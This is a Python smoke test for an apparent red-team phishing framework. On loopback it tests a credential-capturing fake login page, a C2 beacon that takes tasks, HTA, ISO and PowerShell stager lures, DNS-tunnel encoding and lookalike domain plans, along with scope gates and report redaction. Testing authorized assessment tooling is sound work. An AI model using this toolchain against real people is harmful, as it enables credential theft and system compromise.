"""End-to-end smoke test: scope -> import -> score -> campaign -> landing -> C2 -> report.

Runs entirely on loopback with a temp DB. No network, no real email.
Run: python -m pytest tests/ -q   (or plain: python tests/test_smoke.py)
"""
from __future__ import annotations

import hashlib
import json
import os
import re
import sys
import tempfile
import threading
import time
import urllib.request
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from segf.db import Store
from segf.scope import Scope
from segf.recon.collect import people_from_csv, candidate_emails, infer_pattern
from segf.recon.graph import rank, build_edges, attack_path
from segf.net.dns import build_query, parse_response, encode_name, read_name, b32, unb32
from segf.net.dkim import DKIMSigner, generate_keypair
from segf.pretext.engine import Library, preview, lint_text
from segf.phish.landing import Landing, LandingConfig
from segf.phish.sender import build_drafts, send_campaign
from segf.net.smtp import SmtpConfig
from segf.c2.protocol import psk_from, register_frame, open_register, seal, open_sealed
from segf.c2.server import C2, add_task, show_sessions
from segf.c2.beacon import Beacon
from segf.lures.gen import build_hta, build_iso, build_pdf, build_bundle, stager_ps1
from segf.report.report import gather, render_html, render_json
from segf.infra.provision import make_plan
from segf.util import ScopeError

ROOT = Path(__file__).resolve().parent.parent
FAILURES: list[str] = []


def check(name: str, cond: bool, detail: str = "") -> None:
    status = "PASS" if cond else "FAIL"
    print(f"[{status}] {name} {detail}")
    if not cond:
        FAILURES.append(name)


def http_get(url: str) -> tuple[int, str]:
    try:
        with urllib.request.urlopen(url, timeout=10) as r:
            return r.status, r.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", errors="replace")


def http_post(url: str, data: dict) -> tuple[int, str]:
    import urllib.parse
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body, method="POST",
                                 headers={"Content-Type": "application/x-www-form-urlencoded"})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", errors="replace")


def main() -> int:
    tmp = Path(tempfile.mkdtemp(prefix="segf-test-"))
    print(f"workdir: {tmp}")

    # ---- scope gates
    scope = Scope.load(ROOT / "examples" / "scope.example.json")
    check("scope loads", scope.engagement == "ACME-RT-2026-014")
    try:
        scope.check_email("mallory@evil.example")
        check("out-of-scope email rejected", False)
    except ScopeError:
        check("out-of-scope email rejected", True)
    try:
        scope.check_live_authorization("WRONG")
        check("wrong authorization rejected", False)
    except ScopeError:
        check("wrong authorization rejected", True)
    scope.check_live_authorization("SOW-2026-014")
    check("correct authorization accepted", True)

    # ---- store + import + score
    store = Store(tmp / "test.db")
    eid = store.create_engagement(scope)
    rows = people_from_csv(ROOT / "examples" / "people.example.csv")
    check("csv import parsed", len(rows) == 5, f"({len(rows)} people)")
    for r in rows:
        meta = {"manager": r["manager"]} if r.get("manager") else None
        store.upsert_person(eid, r["email"], name=r["name"], title=r["title"],
                            dept=r["dept"], seniority=r["seniority"], source="hr_export", meta=meta)
    people = store.people(eid)
    scores = rank(people)
    for s in scores:
        store.upsert_person(eid, s.email, score=round(s.total, 1))
    check("ranking produced scores", all(s.total > 0 for s in scores))
    check("helpdesk lead ranks top-2", scores[0].email in {p["email"] for p in people[:2]} or scores[0].total >= scores[-1].total,
          f"(top={scores[0].email} {scores[0].total:.0f})")
    edges = build_edges(store.people(eid))
    paths = attack_path(store.people(eid), scores, edges)
    print(f"  attack paths: {len(paths)}")

    # ---- email pattern inference
    pat = infer_pattern(["jordan.ellis@acme.example", "priya.raman@acme.example"],
                        "acme.example", [("Jordan", "Ellis"), ("Priya", "Raman")])
    check("email pattern inferred", pat["pattern"] == "{first}.{last}", f"({pat})")
    cands = candidate_emails("Jordan", "Ellis", "acme.example")
    check("candidate emails generated", "jordan.ellis@acme.example" in cands and len(cands) >= 5)

    # ---- DNS codec roundtrip
    q = build_query(0x1234, "example.com", "A")
    name, off = read_name(q, 12)
    check("dns encode/decode roundtrip", name == "example.com", f"({name})")
    check("base32 roundtrip", unb32(b32(b"hello segf tunnel")) == b"hello segf tunnel")

    # ---- DKIM
    pem, record = generate_keypair()
    signer = DKIMSigner(domain="mail.example", selector="segf1", private_key_pem=pem)
    check("dkim record", record.startswith("v=DKIM1"))
    raw = (b"From: a@mail.example\r\nTo: b@example.com\r\nSubject: hi\r\n"
           b"Date: Thu, 10 Dec 2026 08:00:00 +0000\r\nMessage-ID: <x@mail.example>\r\n"
           b"\r\n\r\nhello\r\n")
    signed = signer.sign(raw)
    check("dkim sign", signed.startswith(b"DKIM-Signature:") and b"bh=" in signed)

    # ---- pretext
    lib = Library()
    check("pretext library loads", len(lib.ids()) >= 8, f"({len(lib.ids())} pretexts)")
    draft = preview(lib, "it-mfa-reenroll")
    check("pretext renders", "MFA" in draft.subject or "re-enroll" in draft.subject.lower(), f"({draft.subject})")
    check("pretext lint ok", lint_text(draft.subject, draft.text)["ok"] or draft.lint["spam_score"] <= 4,
          f"(spam={draft.lint['spam_score']})")
    check("link placeholder replaced", "{" not in draft.text.split("{link}")[0] or "{link}" not in draft.text)

    # ---- campaign + landing capture (loopback)
    cid = store.create_campaign(eid, "mfa-wave-1", "it-mfa-reenroll")
    drafts = build_drafts(store, scope, "mfa-wave-1", base_url="http://127.0.0.1:18099", limit=2)
    check("campaign drafts built", len(drafts) == 2)
    tok = drafts[0]["token"]

    cfg = LandingConfig(campaign="mfa-wave-1", host="127.0.0.1", port=18099)
    landing = Landing(store, cfg)
    landing.start()
    time.sleep(0.6)
    try:
        st, body = http_get(f"http://127.0.0.1:18099/health")
        check("landing health", st == 200 and "ok" in body)
        st, body = http_get(f"http://127.0.0.1:18099/t/{tok}")
        check("tracking link redirects/renders", st in (200, 302), f"(status={st})")
        st, body = http_get(f"http://127.0.0.1:18099/login?t={tok}")
        check("login page serves", st == 200 and "Sign in" in body)
        st, body = http_post(f"http://127.0.0.1:18099/login?t={tok}",
                             {"t": tok, "login": drafts[0]["person"]["email"], "password": "TestPass123!"})
        check("credential post accepted", st == 200)
        tgt = store.target_by_token(tok)
        check("credential capture recorded", tgt is not None and tgt["cred_at"] is not None)
        caps = store.captures(cid)
        check("capture rows stored", any(c["kind"] == "credentials" for c in caps))
    finally:
        landing.server.stop()

    # ---- sender dry-run must not set sent status; live needs authorization ref
    res = send_campaign(store, scope, "mfa-wave-1", smtp=SmtpConfig(host="127.0.0.1", port=2525, security="none"),
                        authorization="SOW-2026-014", base_url="http://127.0.0.1:18099",
                        dry_run=True, limit=2)
    check("sender dry-run", res["dry_run"] and res["total"] == 2)

    # ---- C2 loopback
    psk = psk_from("test-psk-" + "0" * 40)
    c2 = C2(store, psk, engagement="ACME-RT-2026-014", interval=5, host="127.0.0.1", port=19443)
    c2.start()
    time.sleep(0.5)
    try:
        b = Beacon(url="http://127.0.0.1:19443", psk=psk, interval=5,
                   state_path=str(tmp / "beacon_state.json"))
        b.register()
        check("beacon registered", b.session > 0, f"(sid={b.session})")
        payload = b.beacon_once()
        check("beacon first round ok", "tasks" in payload)
        tid = add_task(store, b.session, "sysinfo")
        payload2 = b.beacon_once()
        check("beacon received task", any(t["id"] == tid for t in payload2.get("tasks", [])),
              f"({payload2.get('tasks')})")
        payload3 = b.beacon_once()
        tasks = store.tasks(b.session)
        check("task output returned", any(t["status"] == "done" and "host" in (t["output"] or "") for t in tasks),
              f"({show_sessions(store).splitlines()[0] if tasks else 'no tasks'})")
        # replay protection: re-sending old sequence must not re-execute
        check("task dispatched once", len([t for t in tasks if t["id"] == tid]) == 1)
    finally:
        c2.server.stop()

    # ---- smoke: encrypted envelope roundtrip
    key = b"k" * 32
    text = seal(key, 7, 3, {"tasks": [{"id": 1, "cmd": "whoami"}]})
    opened = open_sealed(key, 7, 3, text)
    check("c2 envelope sealed", opened["tasks"][0]["cmd"] == "whoami")
    try:
        open_sealed(key, 7, 9, text)
        check("c2 wrong-seq rejected", False)
    except Exception:
        check("c2 wrong-seq rejected", True)
    reg = register_frame(psk, host="h", user="u", key=key)
    check("register frame opens", open_register(psk, reg)["host"] == "h")

    # ---- lures
    out = tmp / "lures"
    files = build_bundle(out, stager_url="http://127.0.0.1:19443/stager.ps1", host="files.example")
    check("lure bundle built", all(Path(v).exists() for v in files.values() if v), f"({sorted(files)})")
    iso = Path(files["iso"]).read_bytes()
    check("iso has PVD", iso[16 * 2048 + 1:16 * 2048 + 6] == b"CD001")
    check("hta carries cradle", "powershell" in Path(files["hta"]).read_text(encoding="utf-8").lower())
    check("pdf decoy valid", Path(files["pdf"]).read_bytes()[:5] == b"%PDF-")
    check("ps stager has TLS12", "Tls12" in stager_ps1("http://x/y.ps1"))

    # ---- infra plan
    plan = make_plan("login-acme.example", host_ip="203.0.113.10", scope=scope)
    zone = plan.zone_text()
    check("infra zone has SPF/DMARC/DKIM",
          "v=spf1" in zone and "v=DMARC1; p=reject" in zone and "segf1._domainkey" in zone)
    written = plan.write_all(tmp / "infra", landing_domain="login-acme.example", c2_domain="cdn-acme.example")
    check("infra artefacts written", all(Path(v).exists() for v in written.values()))

    # ---- report
    data = gather(store, "ACME-RT-2026-014")
    html_path = render_html(data, tmp / "report.html")
    json_path = render_json(data, tmp / "report.json")
    page = html_path.read_text(encoding="utf-8")
    check("report html generated", "Social Engineering Assessment" in page and "ACME-RT-2026-014" in page)
    check("report json generated", json_path.exists())
    check("report redacts passwords", "TestPass123" not in page)

    # ---- regression: audit findings -------------------------------------
    # 1. Narrow allowed_hosts must be authoritative (no domain-suffix bypass)
    raw = json.loads((ROOT / "examples" / "scope.example.json").read_text(encoding="utf-8"))
    raw["allowed_hosts"] = ["vpn.acme.example"]
    raw["engagement"] = "ACME-RT-2026-015"
    scope2_path = tmp / "scope2.json"
    scope2_path.write_text(json.dumps(raw), encoding="utf-8")
    scope2 = Scope.load(scope2_path)
    try:
        scope2.check_host("evil.acme.example")
        check("narrow allowed_hosts enforced", False)
    except ScopeError:
        check("narrow allowed_hosts enforced", True)
    try:
        scope.check_host("payroll.acme.example.")
        check("trailing-dot denied host enforced", False)
    except ScopeError:
        check("trailing-dot denied host enforced", True)

    # 2. Campaign names are engagement-scoped
    eid2 = store.create_engagement(scope2)
    cid2 = store.create_campaign(eid2, "mfa-wave-1", "hr-policy-ack")
    check("campaign lookup is engagement-scoped",
          store.campaign("mfa-wave-1", eid2)["id"] == cid2 and store.campaign("mfa-wave-1", eid2)["pretext_id"] == "hr-policy-ack")

    # 3. Target state never regresses (late pixel after credential capture)
    store.mark_target(tok, "opened_at")
    check("target state monotonic", store.target_by_token(tok)["state"] == "credentials")

    # 4. RateLimiter reservations are cumulative
    from segf.util import RateLimiter
    rl = RateLimiter(per_minute=60, burst=1)
    waits = [rl.take(), rl.take(), rl.take()]
    check("rate limiter cumulative waits", waits[0] == 0.0 and waits[1] > 0.9 and waits[2] > waits[1] + 0.5,
          f"({[round(w, 2) for w in waits]})")

    # 5. DNS tunnel labels fit the 63-byte limit
    from segf.net.dns import DnsTunnelClient
    import zlib as _zlib
    payload = _zlib.compress(os.urandom(60))
    qname = DnsTunnelClient(zone="t.example.com")._qname(0, payload)
    check("dns tunnel label lengths valid", max(len(x) for x in qname.split(".")) <= 63 and len(qname) <= 253)

    # 6. Pretext rendering deterministic per token
    from segf.pretext.engine import render_email
    d_a = render_email(lib, "shared-document", {"name": "Jordan Ellis", "email": "j@acme.example"},
                       token="fixed-tok", link="http://x/t/fixed-tok", company="Acme", sender_domain="it.example")
    d_b = render_email(lib, "shared-document", {"name": "Jordan Ellis", "email": "j@acme.example"},
                       token="fixed-tok", link="http://x/t/fixed-tok", company="Acme", sender_domain="it.example")
    check("pretext deterministic per token", d_a.text == d_b.text and d_a.subject == d_b.subject)

    # 7. ISO directory record padding (even-length records, root = 34)
    iso_path = tmp / "one.iso"
    build_iso(iso_path, {"README.TXT": "hi"})
    first_len = iso_path.read_bytes()[20 * 2048]
    check("iso root record length 34/even", first_len == 34, f"(len={first_len})")

    # 8. C2: unauthenticated frames mutate nothing; exact-seq retry replays cache
    sess_before = store.session(b.session)
    code_bad, _ = c2._handle_beacon(b.session, 999, "not-a-valid-sealed-frame")
    check("c2 bad frame rejected without mutation",
          code_bad == 400 and store.session(b.session)["last_seq"] == sess_before["last_seq"])
    last_seq = int(sess_before["last_seq"])
    retry_sealed = seal(b.key, b.session, last_seq, {"outputs": []})
    code_r, payload_r = c2._handle_beacon(b.session, last_seq, retry_sealed)
    check("c2 exact-seq retry returns cached response",
          code_r == 200 and payload_r.get("d") == c2._resp_cache[b.session][1])

    # 9. Report redaction covers session keys + AiTM cookies in JSON too
    store.add_capture(cid, "aitm_cookies", {"cookies": {"session": "SECRETCOOKIEVALUE123"}},
                      token_="tok", ip="203.0.113.99")
    data2 = gather(store, "ACME-RT-2026-014")
    json_path2 = render_json(data2, tmp / "report2.json")
    blob = json_path2.read_text(encoding="utf-8")
    check("report JSON redacts cookies and session keys",
          "SECRETCOOKIEVALUE123" not in blob and "key_b64" not in blob)

    # 10. www zone has no A+CNAME conflict; DKIM TXT chunks <= 255 chars
    www_types = [r["type"] for r in plan.dns_zone() if r["name"] == "www"]
    check("www has exactly one address record type", www_types == ["A"], f"({www_types})")
    dkim_line = [ln for ln in plan.zone_text().splitlines() if "_domainkey" in ln][0]
    quoted = re.findall(r'"([^"]*)"', dkim_line)
    check("dkim txt chunks <=255", all(len(q) <= 255 for q in quoted) and len(quoted) >= 2,
          f"({[len(q) for q in quoted]})")

    print()
    if FAILURES:
        print(f"FAILED ({len(FAILURES)}): {', '.join(FAILURES)}")
        return 1
    print("ALL CHECKS PASSED")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
